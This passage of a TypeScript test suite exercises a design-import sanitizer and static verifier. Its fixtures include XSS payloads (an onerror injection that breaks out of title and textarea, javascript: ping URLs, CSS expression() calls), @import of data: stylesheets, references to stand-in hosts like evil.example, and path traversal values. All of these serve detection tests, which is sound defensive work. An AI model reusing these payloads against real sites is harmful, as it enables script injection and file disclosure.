      const html = `<!DOCTYPE html><html><head><style>.x{background:${splitUrl}} ${splitImport}</style></head><body><div style="background:${splitUrl}"></div></body></html>`;
      const out = applyHtmlFixes(html, { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() });
      expect(out).not.toContain('evil.example');
      expect(out).not.toMatch(/@import/i);
      expect(out).not.toMatch(/\\\r?\n/);
      expect(findExternalUrls(out)).toEqual([]);
      expect(findActiveHtmlContent(out)).toEqual([]);
      const svgOut = neutralizeSvgExternalUrls(`<svg xmlns="http://www.w3.org/2000/svg">
<style>.x{background:${splitUrl}} ${splitImport}</style>
<rect style="background:${splitUrl}" width="1" height="1"/></svg>`);
      expect(svgOut).not.toContain('evil.example');
      expect(svgOut).not.toMatch(/@import/i);
      expect(svgOut).not.toMatch(/\\\r?\n/);
      expect(findExternalUrls(svgOut)).toEqual([]);
      expect(findActiveHtmlContent(svgOut)).toEqual([]);
    }
  });

  it('rewrites entity-encoded srcset sources', () => {
    const target = '../_shared/assets/111111111111.png';
    const out = rewriteAssetRefs(
      '<img srcset="assets&#47;a.png 1x, assets&#x2f;a.png 2x">',
      'a.png',
      target,
    );
    expect(out).toBe(`<img srcset="${target} 1x, ${target} 2x">`);
    const withEntityComma = rewriteAssetRefs(
      '<img srcset="assets&#47;a.png 1x&#44; assets&#x2f;a.png 2x">',
      'a.png',
      target,
    );
    expect(withEntityComma).toBe(`<img srcset="${target} 1x&#44; ${target} 2x">`);
    const withoutEntitySemicolons = rewriteAssetRefs(
      '<img srcset="assets&#47;a.png 1x&#44 assets&#x2f;a.png 2x&#x2C assets/a.png 3x">',
      'a.png',
      target,
    );
    expect(withoutEntitySemicolons).toBe(
      `<img srcset="${target} 1x&#44 ${target} 2x&#x2C ${target} 3x">`,
    );
  });

  it('detects protocol-relative URLs after delimiters, masks mixed comments, and ignores JSON keys', () => {
    for (const input of [
      'x //cdn.example/a.png',
      'x;//cdn.example/a.png',
      'x\n//cdn.example/a.png',
      'x\r\n//cdn.example/a.png',
      'x\t//cdn.example/a.png',
    ]) {
      expect(findExternalUrls(input)).toEqual(['//cdn.example/a.png']);
    }
    expect(findExternalUrls('x // comment //cdn.example/a.png\nfoo();')).toEqual([]);
    const seen: string[] = [];
    const converted = transformExternalUrls(
      'const u = "https://cdn.example/a.png"; // comment //cdn.example/b.png\nx',
      (url) => {
        seen.push(url);
        return 'LOCAL';
      },
    );
    expect(seen).toEqual(['https://cdn.example/a.png']);
    expect(converted).toBe('const u = "LOCAL"; // comment //cdn.example/b.png\nx');
    for (const input of ['x //cdn.example/a.png', 'x;//cdn.example/a.png', 'x\n//cdn.example/a.png']) {
      const result = cleanJsonExternalUrls({ src: input }, (name) => `../_shared/assets/${name}`);
      expect(JSON.stringify(result.value)).not.toContain('cdn.example');
      expect(result.changes).toEqual([
        { path: 'src', url: '//cdn.example/a.png', action: 'rewritten', target: '../_shared/assets/a.png' },
      ]);
    }
    const withComment = cleanJsonExternalUrls(
      { src: 'x //cdn.example/a.png //comment\nfoo();' },
      (name) => `../_shared/assets/${name}`,
    );
    expect(withComment.value.src).toBe('x ../_shared/assets/a.png //comment\nfoo();');
    const keyed = {
      'https://cdn.example/key': 'safe',
      nested: { 'javascript:alert(1)': 'safe' },
    };
    expect(findJsonExternalUrls(keyed)).toEqual([]);
    expect(cleanJsonExternalUrls(keyed, () => null).value).toEqual(keyed);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body>x //cdn.example/ws.png \ny;//cdn.example/sc.png \nz\n//cdn.example/nl.png</body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        wsSrc: 'x //cdn.example/json-ws.png ',
        scSrc: 'x;//cdn.example/json-sc.png ',
        nlSrc: 'x\n//cdn.example/json-nl.png',
        'https://cdn.example/key': 'safe',
        'javascript:alert(1)': 'safe',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      for (const url of [
        '//cdn.example/ws.png', '//cdn.example/sc.png', '//cdn.example/nl.png',
        '//cdn.example/json-ws.png', '//cdn.example/json-sc.png', '//cdn.example/json-nl.png',
      ]) {
        expect(errors).toContain(url);
      }
      expect(errors).not.toContain('cdn.example/key');
      expect(errors).not.toContain('javascript:alert(1)');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects comment-obfuscated active CSS imports and escaped expressions in static verification', () => {
    const badHtml = '<!DOCTYPE html><html><head><style>@import/**/"data:text/css,body{color:red}";.x{width:\\65 xpression(alert(1))}</style></head><body></body></html>';
    const badCss = '@import/**/"data:text/css,body{color:red}";.x{width:\\65 xpression(alert(1))}';
    const hashCss = createHash('sha1').update(badCss).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': badHtml,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      '_shared/assets/a.css': badCss,
      [`_shared/assets/${hashCss}.css`]: badCss,
    });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/active URL in CSS/);
      expect(errors).toMatch(/CSS expression\(\)/);
      expect(res.globalErrors.join('\n')).toMatch(/active URL in CSS/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('handles quoted @import rules without whitespace in rewrite, import, and verifier paths', () => {
    const target = '../_shared/assets/111111111111.png';
    const rewritten = rewriteAssetRefs(
      '<style>@import"assets/a.png";@import\'assets/a.png\';</style>',
      'a.png',
      target,
    );
    expect(rewritten).not.toContain('assets/a.png');
    expect(rewritten).toContain(`@import"${target}"`);
    expect(rewritten).toContain(`@import'${target}'`);
    const bad = `<!DOCTYPE html><html><head><style>@import"data:text/css,body{color:red}";@import'data:text/css,body{color:blue}';</style></head><body></body></html>`;
    const out = applyHtmlFixes(bad, {
      fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map(),
    });
    expect(out).not.toMatch(/data:text\/css/i);
    expect(findActiveHtmlContent(out)).toEqual([]);
    const root = buildBatch({
      'Screen1/index.html': bad,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/active URL in CSS/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('removes and rejects xml-stylesheet processing instructions in SVG', () => {
    const svgText = '<svg xmlns="http://www.w3.org/2000/svg"><?xml-stylesheet href="data:text/css,rect{fill:red}"?><rect width="1" height="1"/></svg>';
    const out = neutralizeSvgExternalUrls(svgText);
    expect(out).not.toMatch(/xml-stylesheet|data:text\/css/i);
    expect(findActiveHtmlContent(out)).toEqual([]);
    expect(neutralizeSvgExternalUrls('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"></svg>'))
      .toContain('<?xml version="1.0"?>');
    expect(findActiveHtmlContent(svgText).join('\n')).toMatch(/xml-stylesheet/);
    const hash = createHash('sha1').update(svgText).digest('hex').slice(0, 12);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body><img src="../_shared/assets/${hash}.svg"></body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
      [`_shared/assets/${hash}.svg`]: svgText,
    });
    try {
      const res = verifyBatchStatic(root);
      expect(res.globalErrors.join('\n')).toMatch(/xml-stylesheet/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('imports assets referenced from generic SVG fill URL attributes', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const asset = '<svg width="10" height="10" xmlns="http://www.w3.org/2000/svg"><rect width="1" height="1" fill="red"/></svg>';
      const html = '<!DOCTYPE html><html><body><svg><rect width="10" height="10" fill="url(assets/a.svg)"/></svg></body></html>';
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: html },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: asset },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      const log = execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outHtml = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const assetName = sharedAssetName(neutralizeSvgExternalUrls(asset), 'svg');
      expect(outHtml).not.toContain('assets/a.svg');
      expect(outHtml).toContain(`url(../_shared/assets/${assetName})`);
      expect(existsSync(join(out, '_shared/assets', assetName))).toBe(true);
      expect(log).not.toMatch(/unreferenced assets dropped=[1-9]/);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('verifies local references in generic SVG URL attributes', () => {
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body><svg><rect fill="url(../_shared/assets/missing.svg)"/></svg></body></html>',
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const r = res.results.get('Screen1')!;
      expect(r.missing).toBe(1);
      expect(r.errors.join('\n')).toContain('../_shared/assets/missing.svg');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('does not end an HTML style block at a namespace-prefixed close tag', () => {
    const badHtml = '<!DOCTYPE html><html><head><style>/*</foo:style>*/width:expression(alert(1))}</style></head><body></body></html>';
    expect(findActiveHtmlContent(badHtml).join('\n')).toMatch(/CSS expression\(\)/);
    const root = buildBatch({
      'Screen1/index.html': badHtml,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      expect(res.results.get('Screen1')!.errors.join('\n')).toMatch(/CSS expression\(\)/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('handles multi-URL ping references across rewrite, extraction, and sanitization', () => {
    const target = '../_shared/assets/111111111111.png';
    expect(rewriteAssetRefs(
      '<a ping="assets/a.png assets/b.png\tassets/a.png">x</a>',
      'a.png',
      target,
    )).toBe(`<a ping="${target} assets/b.png\t${target}">x</a>`);
    expect(rewriteAssetRefs(
      '{"ping":"assets/a.png assets/b.png"}',
      'a.png',
      target,
    )).toBe(`{"ping":"${target} assets/b.png"}`);
    expect(extractHtmlRefs(
      '<a ping="https://cdn.example/a https://cdn.example/b">x</a>',
    )).toEqual([
      { ref: 'https://cdn.example/a', kind: 'a ping' },
      { ref: 'https://cdn.example/b', kind: 'a ping' },
    ]);
    const active = '<a href="#ok" ping="#ok javascript:alert(1)">x</a>';
    expect(findActiveHtmlContent(active).join('\n')).toMatch(/active URL in <a ping>/);
    const fixed = applyHtmlFixes(
      `<!DOCTYPE html><html><body>${active}</body></html>`,
      { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() },
    );
    expect(fixed).not.toContain('ping=');
    expect(findActiveHtmlContent(fixed)).toEqual([]);
    expect(findExternalUrls('<a ping="foo //intranet">x</a>')).toEqual(['//intranet']);
    expect(findExternalUrls('<a ping="foo\t//Evil.com/x">x</a>')).toEqual(['//Evil.com/x']);
    expect(verifyFindExternalUrls('<a ping="foo\t//Evil.com/x">x</a>')).toEqual(['//Evil.com/x']);
    const root = buildBatch({
      'Screen1/index.html': `<!DOCTYPE html><html><body>${active}</body></html>`,
      'Screen1/arkUIDSL.json': '{}',
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toMatch(/active URL in <a ping>/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('masks only actual data URIs and preserves data-like label prefixes', () => {
    for (const input of [
      '--data:url(http://evil.example/x.png)',
      '-data:url(http://evil.example/x.png)',
      'x-data:url(http://evil.example/x.png)',
    ]) {
      expect(findExternalUrls(input)).toEqual(['http://evil.example/x.png']);
      expect(verifyFindExternalUrls(input)).toEqual(['http://evil.example/x.png']);
    }
    expect(findExternalUrls('url(data:image/png;base64,aHR0cHM6Ly9leGFtcGxl)')).toEqual([]);
    expect(verifyFindExternalUrls('url(data:image/png;base64,aHR0cHM6Ly9leGFtcGxl)')).toEqual([]);
    const cleaned = cleanJsonExternalUrls(
      { src: '--data:url(http://evil.example/x.png)' },
      () => null,
    );
    expect(cleaned.value).toEqual({});
    expect(cleaned.changes).toEqual([
      { path: 'src', url: 'http://evil.example/x.png', action: 'dropped' },
    ]);
  });

  it('detects protocol-relative URLs in CSS, ping, JSON, and IPv6 contexts', () => {
    expect(findExternalUrls('url( //Evil.com/x )')).toEqual(['//Evil.com/x']);
    expect(findExternalUrls('url( //intranet )')).toEqual(['//intranet']);
    expect(findExternalUrls('url(//[2001:DB8::1]/x)')).toEqual(['//[2001:DB8::1]/x']);
    expect(findExternalUrls('{"backgroundImage":"url( //Evil.com/a.png )"}'))
      .toEqual(['//Evil.com/a.png']);
    expect(verifyFindExternalUrls('url( //Evil.com/x )')).toEqual(['//Evil.com/x']);
    expect(transformExternalUrls(
      '{"backgroundImage":"url( //Evil.com/a.png )"}',
      () => 'LOCAL',
    )).toBe('{"backgroundImage":"url( LOCAL )"}');
    expect(cleanJsonExternalUrls(
      { backgroundImage: 'url( //Evil.com/a.png )' },
      (name) => `../_shared/assets/${name}`,
    ).value).toEqual({ backgroundImage: 'url( ../_shared/assets/a.png )' });
    expect(findExternalUrls('var x=1; // single-label host comment\nfoo();')).toEqual([]);
    expect(findExternalUrls('// intranet is a comment\nfoo();')).toEqual([]);
  });

  it('resolves remote PNGs through the SVG-preferred basename index', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const localSvg = neutralizeSvgExternalUrls(svg(12, 12).toString('utf8'));
      const bothSvg = neutralizeSvgExternalUrls(svg(24, 24).toString('utf8'));
      const bothPng = png(24, 24);
      const html = `<!DOCTYPE html><html><body>
<img src="https://cdn.example/pix/remote.png"><img src="https://cdn.example/pix/both.png">
</body></html>`;
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: html },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/remote.svg', data: localSvg },
        { name: 'Screen1/assets/both.png', data: bothPng },
        { name: 'Screen1/assets/both.svg', data: bothSvg },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      const log = execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outHtml = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      expect(log).toContain('dropped remote images=0');
      expect(log).toContain('unreferenced assets dropped=0');
      expect(outHtml.match(/<img\b/g)).toHaveLength(2);
      expect(outHtml).not.toContain('cdn.example');
      expect(outHtml).toContain(`../_shared/assets/${sharedAssetName(localSvg, 'svg')}`);
      expect(outHtml).toContain(`../_shared/assets/${sharedAssetName(bothSvg, 'svg')}`);
      expect(readdirSync(join(out, '_shared/assets')).sort()).toEqual([
        sharedAssetName(bothSvg, 'svg'),
        sharedAssetName(localSvg, 'svg'),
      ].sort());
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rewrites entity-whitespace ping lists and srcset candidates', () => {
    const target = '../_shared/assets/111111111111.png';
    expect(rewriteAssetRefs(
      '<a ping="assets/a.png&#32;assets/b.png">x</a>',
      'a.png',
      target,
    )).toBe(`<a ping="${target}&#32;assets/b.png">x</a>`);
    expect(rewriteAssetRefs(
      '<a ping="assets/a.png&#9;assets/b.png&#x20;assets/a.png">x</a>',
      'a.png',
      target,
    )).toBe(`<a ping="${target}&#9;assets/b.png&#x20;${target}">x</a>`);
    expect(rewriteAssetRefs(
      '<a ping="assets/a.png&Tab;assets/b.png">x</a>',
      'a.png',
      target,
    )).toBe(`<a ping="${target}&Tab;assets/b.png">x</a>`);
    expect(rewriteAssetRefs(
      '<img srcset="assets/a.png&#32;1x, assets/a.png 2x">',
      'a.png',
      target,
    )).toBe(`<img srcset="${target}&#32;1x, ${target} 2x">`);
    expect(rewriteAssetRefs(
      '<img srcset=assets/a.png>',
      'a.png',
      target,
    )).toBe(`<img srcset=${target}>`);
    expect(rewriteAssetRefs(
      '{"srcset":"assets/a.png 1x, assets/b.png 2x"}',
      'a.png',
      target,
    )).toBe(`{"srcset":"${target} 1x, assets/b.png 2x"}`);
  });

  it('detects single-label protocol-relative URLs followed by srcset descriptors in JSON', () => {
    expect(findExternalUrls('//intranet 1x')).toEqual(['//intranet']);
    expect(verifyFindExternalUrls('//intranet 1x')).toEqual(['//intranet']);
    const cleaned = cleanJsonExternalUrls(
      { ping: '//intranet 1x', srcset: '//intranet 2x' },
      (name) => `../_shared/assets/${name}`,
    );
    expect(cleaned.value).toEqual({
      ping: '../_shared/assets/intranet 1x',
      srcset: '../_shared/assets/intranet 2x',
    });
    expect(cleaned.changes).toEqual([
      { path: 'ping', url: '//intranet', action: 'rewritten', target: '../_shared/assets/intranet' },
      { path: 'srcset', url: '//intranet', action: 'rewritten', target: '../_shared/assets/intranet' },
    ]);
    const dropped = cleanJsonExternalUrls({ ping: '//intranet 1x' }, () => null);
    expect(dropped.value).toEqual({});
    expect(dropped.changes).toEqual([
      { path: 'ping', url: '//intranet', action: 'dropped' },
    ]);
  });

  it('extracts and verifies JSON ping and srcset list references', () => {
    expect(extractJsonSrcRefs({
      ping: 'assets/a.png assets/b.png',
      srcset: 'assets/a.png 1x, assets/b.png 2x',
    })).toEqual([
      { ref: 'assets/a.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/b.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/a.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/b.png', kind: 'arkUIDSL asset' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        ping: 'assets/a.png assets/b.png',
        srcset: 'assets/a.png 1x, assets/b.png 2x',
        remotePing: 'https://cdn.example/rem-a.png https://cdn.example/rem-b.png',
        remoteSrcset: 'https://cdn.example/rem-c.png 1x, https://cdn.example/rem-d.png 2x',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/a.png': verifyPng(10, 10),
      'Screen1/assets/b.png': verifyPng(12, 12),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(res.results.get('Screen1')!.refs).toBeGreaterThanOrEqual(4);
      expect(errors).not.toMatch(/missing.*assets\/(?:a|b)\.png/);
      for (const name of ['rem-a.png', 'rem-b.png', 'rem-c.png', 'rem-d.png']) {
        expect(errors).toContain(`external URL in arkUIDSL.json: https://cdn.example/${name}`);
      }
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('treats uppercase JSON ping and srcset keys as lists in verification', () => {
    expect(extractJsonSrcRefs({
      SRCSET: 'assets/a.png 1x, assets/b.png 2x',
      PING: 'assets/a.png assets/b.png',
    })).toEqual([
      { ref: 'assets/a.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/b.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/a.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/b.png', kind: 'arkUIDSL asset' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        SRCSET: '../_shared/assets/missing-1x.svg 1x, assets/a.svg 2x',
        PING: 'https://cdn.example/rem.png assets/a.svg',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/a.svg': svg(12, 12),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('missing file: ../_shared/assets/missing-1x.svg');
      expect(errors).toContain('external URL in arkUIDSL.json: https://cdn.example/rem.png');
      expect(errors).not.toContain('missing file: assets/a.svg');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('imports local and remote JSON ping and srcset list assets', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const aSvg = svg(10, 10);
      const bSvg = svg(12, 12);
      const raSvg = svg(14, 14);
      const rbSvg = svg(16, 16);
      const json = {
        local: {
          ping: 'assets/a.svg assets/b.svg',
          srcset: 'assets/a.svg 1x, assets/b.svg 2x',
        },
        remote: {
          ping: 'https://cdn.example/pix/remote-a.svg https://cdn.example/pix/remote-b.svg',
          srcset: 'https://cdn.example/pix/remote-a.svg 1x, https://cdn.example/pix/remote-b.svg 2x',
        },
      };
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: '<!DOCTYPE html><html><body></body></html>' },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: JSON.stringify(json) },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: aSvg },
        { name: 'Screen1/assets/b.svg', data: bSvg },
        { name: 'Screen1/assets/remote-a.svg', data: raSvg },
        { name: 'Screen1/assets/remote-b.svg', data: rbSvg },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const outJson = JSON.parse(readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8'));
      const target = (data: Buffer) => `../_shared/assets/${sharedAssetName(neutralizeSvgExternalUrls(data.toString('utf8')), 'svg')}`;
      expect(outJson.local.ping).toBe(`${target(aSvg)} ${target(bSvg)}`);
      expect(outJson.local.srcset).toBe(`${target(aSvg)} 1x, ${target(bSvg)} 2x`);
      expect(outJson.remote.ping).toBe(`${target(raSvg)} ${target(rbSvg)}`);
      expect(outJson.remote.srcset).toBe(`${target(raSvg)} 1x, ${target(rbSvg)} 2x`);
      expect(readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8')).not.toContain('cdn.example');
      const verify = verifyBatchStatic(out);
      expect(verify.results.get('Screen1')!.errors).toEqual([]);
      expect(verify.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('treats title and textarea as RCDATA and escapes angle brackets in attributes', () => {
    const opts = {
      fonts: new Map<string, Buffer>(),
      missingFonts: new Set<string>(),
      sharedFonts: new Map<string, Buffer>(),
    };
    const payload = '<title><img alt="</title><img src=\'x\' onerror=\'window.__xss=1\'>">';
    const raw = `<!DOCTYPE html><html><head></head><body>${payload}</body></html>`;
    expect(checkHtmlWellFormed(raw)).toBeNull();
    expect(findActiveHtmlContent(raw).join('\n')).toMatch(/event handler onerror/);
    const sanitized = applyHtmlFixes(raw, opts);
    expect(sanitized).not.toMatch(/onerror/i);
    expect(sanitized).not.toContain('<img alt="</title>');
    expect(sanitized).toContain('&lt;img alt="</title>');
    expect(findActiveHtmlContent(sanitized)).toEqual([]);
    const textarea = '<textarea><img alt="</textarea><img src=x onerror=alert(1)>">';
    expect(checkHtmlWellFormed(textarea)).toBeNull();
    expect(findActiveHtmlContent(textarea).join('\n')).toMatch(/event handler onerror/);
    expect(checkHtmlWellFormed('<title><b></title>')).toBeNull();
    const attrHtml = applyHtmlFixes(
      '<!DOCTYPE html><html><body><div title="a<b>c">x</div></body></html>',
      opts,
    );
    expect(attrHtml).toContain('title="a&lt;b&gt;c"');
  });

  it('detects single-label protocol-relative URLs before trailing srcset commas', () => {
    expect(findExternalUrls('//intranet 1x, assets/b.png 2x')).toEqual(['//intranet']);
    expect(findExternalUrls('//intranet 1x,')).toEqual(['//intranet']);
    expect(findExternalUrls('//intranet 1x, //cdn.example/c.png 2x'))
      .toEqual(['//intranet', '//cdn.example/c.png']);
    expect(findJsonExternalUrls({ srcset: '//intranet 1x, assets/b.png 2x' }))
      .toEqual([{ path: 'srcset', url: '//intranet' }]);
    const cleaned = cleanJsonExternalUrls(
      { srcset: '//intranet 1x, assets/b.png 2x' },
      () => null,
    );
    expect(cleaned.value).toEqual({});
    expect(cleaned.changes).toEqual([
      { path: 'srcset', url: '//intranet', action: 'dropped' },
    ]);
  });

  it('does not treat colon-containing CSS shorthand JSON values as URL refs', () => {
    expect(extractJsonSrcRefs({
      style: 'background:url(assets/a.png)',
      color: 'color:red',
    })).toEqual([
      { ref: 'assets/a.png', kind: 'arkUIDSL url' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        style: 'background:url(assets/a.svg)',
        color: 'color:red',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/a.svg': svg(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const result = verifyBatchStatic(root).results.get('Screen1')!;
      const errors = result.errors.join('\n');
      expect(errors).not.toContain('points outside batch');
      expect(errors).not.toContain('not a local file');
      expect(result.missing).toBe(0);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('ignores CSS numeric slash values in JSON asset extraction', () => {
    expect(extractJsonSrcRefs({
      fontSize: '16px/1.5',
      font: 'italic 12px/1.5',
      backgroundImage: 'assets/a.png',
      icon: './icon.png',
      bare: 'logo.svg',
    })).toEqual([
      { ref: 'assets/a.png', kind: 'arkUIDSL asset' },
      { ref: 'icon.png', kind: 'arkUIDSL asset' },
      { ref: 'logo.svg', kind: 'arkUIDSL asset' },
    ]);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        fontSize: '16px/1.5',
        font: 'italic 12px/1.5',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const result = verifyBatchStatic(root).results.get('Screen1')!;
      expect(result.errors).toEqual([]);
      expect(result.missing).toBe(0);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('verifies missing and escaping local refs in non-src JSON values and list entries', () => {
    expect(extractJsonSrcRefs({
      backgroundImage: '../_shared/assets/missing-bg.png',
      ping: '../_shared/assets/missing-ping.png assets/local.png',
      srcset: '../_shared/assets/missing-1x.png 1x, ../_shared/assets/missing-2x.png 2x',
    })).toEqual([
      { ref: '../_shared/assets/missing-bg.png', kind: 'arkUIDSL asset' },
      { ref: '../_shared/assets/missing-ping.png', kind: 'arkUIDSL asset' },
      { ref: 'assets/local.png', kind: 'arkUIDSL asset' },
      { ref: '../_shared/assets/missing-1x.png', kind: 'arkUIDSL asset' },
      { ref: '../_shared/assets/missing-2x.png', kind: 'arkUIDSL asset' },
    ]);
    expect(extractJsonSrcRefs({ icon: 'assets/../../secret.png' })).toEqual([
      { ref: 'assets/../../secret.png', kind: 'arkUIDSL asset' },
    ]);
    const missingRoot = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        backgroundImage: '../_shared/assets/missing-bg.svg',
        ping: '../_shared/assets/missing-ping.svg assets/local.svg',
        srcset: '../_shared/assets/missing-1x.svg 1x, ../_shared/assets/missing-2x.svg 2x',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
      'Screen1/assets/local.svg': svg(1, 1),
    }, { dirs: ['_shared/assets'] });
    const escapeRoot = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        backgroundImage: '../_shared/assets/../../secret.png',
        icon: 'assets/../../secret.png',
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const missingResult = verifyBatchStatic(missingRoot).results.get('Screen1')!;
      const missingErrors = missingResult.errors.join('\n');
      expect(missingResult.missing).toBe(4);
      for (const name of ['missing-bg.svg', 'missing-ping.svg', 'missing-1x.svg', 'missing-2x.svg']) {
        expect(missingErrors).toContain(`missing file: ../_shared/assets/${name}`);
      }
      const escapeResult = verifyBatchStatic(escapeRoot).results.get('Screen1')!;
      expect(escapeResult.missing).toBe(2);
      expect(escapeResult.errors.join('\n')).toContain(
        'arkUIDSL asset points outside batch: ../_shared/assets/../../secret.png',
      );
      expect(escapeResult.errors.join('\n')).toContain(
        'arkUIDSL asset points outside batch: assets/../../secret.png',
      );
    } finally {
      rmSync(missingRoot, { recursive: true, force: true });
      rmSync(escapeRoot, { recursive: true, force: true });
    }
  });

  it('ignores markup-like text inside RCDATA in verifier and importer ref extraction', () => {
    expect(extractHtmlRefs(
      '<title><img src="assets/phantom-title.png"></title>'
      + '<textarea><img src="assets/phantom-area.png"></textarea>'
